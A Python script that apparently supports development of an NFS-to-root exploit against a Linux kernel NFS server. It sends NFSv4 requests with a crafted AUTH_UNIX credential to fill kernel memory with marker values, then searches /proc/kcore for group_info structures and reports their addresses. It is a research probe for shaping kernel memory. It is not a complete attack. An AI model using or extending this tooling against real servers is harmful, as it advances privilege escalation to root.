#!/usr/bin/env python3
"""scan_gi.py -- find the exact 14-gid array in either byte order.

Primes every slot with uid=0x11111111 and gids 0x22222200+k (k=0..13), then
searches the direct map for the full 60-byte gid array:
  host order (kgid_t, little endian):  00 22 22 22 01 22 22 22 ...
  wire order (XDR, big endian):        22 22 22 00 22 22 22 01 ...
Reports address and 8-byte alignment.  A host-order hit at an 8-aligned
address is a real group_info; wire-order hits are just the request buffer.

usage: sudo python3 scan_gi.py [host] [port]
"""
import os
import struct
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import nfs2root_final as F                        # noqa: E402
from kcore import KCore                           # noqa: E402

UID = 0x11111111
GIDS = [0x22222200 + k for k in range(14)]
LE = b"".join(struct.pack("<I", g) for g in GIDS)
BE = b"".join(struct.pack(">I", g) for g in GIDS)


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
    nf = F.NFS(host, port)
    owner = b"gi-" + os.urandom(6).hex().encode()
    r = nf.call(F.compound(b"", [F.p32(F.OP_EXCHANGE_ID)
                                 + F.p64(int.from_bytes(os.urandom(8), "big"))
                                 + F.opaque(owner) + F.p32(0) + F.p32(0) + F.p32(0)]))
    st, ops = F.walk(r)
    clid = struct.unpack_from(">Q", r, ops[0][2])[0]
    r = nf.call(F.compound(b"", [F.create_session(clid, 1, F.CACHED, 4)]))
    r = nf.call(F.compound(b"", [F.create_session(clid, 2, F.CACHED, 42)]))
    st, ops = F.walk(r)
    sid = r[ops[0][2]:ops[0][2] + 16]
    F.CRED[0] = (UID, GIDS, b"scan")
    for i in range(42):
        nf.call(F.compound(b"", [F.sequence(sid, 1, 1, i)]), F.AUTH_UNIX)
    F.CRED[0] = None
    print("[*] primed session %s" % sid.hex())

    kc = KCore()
    segs = [s for s in kc.segs if s[0] < 0xffffa00000000000]
    chunk = 1 << 25
    nle = nbe = 0
    for lo, hi, off in segs:
        addr = lo
        while addr < hi:
            n = min(chunk, hi - addr)
            kc.f.seek(off + (addr - lo))
            try:
                data = kc.f.read(n)
            except OSError:
                addr += n
                continue
            for pat, name in ((LE, "host"), (BE, "wire")):
                pos = 0
                while True:
                    i = data.find(pat, pos)
                    if i < 0:
                        break
                    va = addr + i
                    if name == "host":
                        nle += 1
                        if nle <= 8:
                            print("[host] %#x align8=%d" % (va, va % 8))
                    else:
                        nbe += 1
                        if nbe <= 8:
                            print("[wire] %#x align8=%d" % (va, va % 8))
                    pos = i + 1
            addr += n
    print("[*] host-order arrays=%d wire-order arrays=%d" % (nle, nbe))
    return 0


if __name__ == "__main__":
    sys.exit(main())
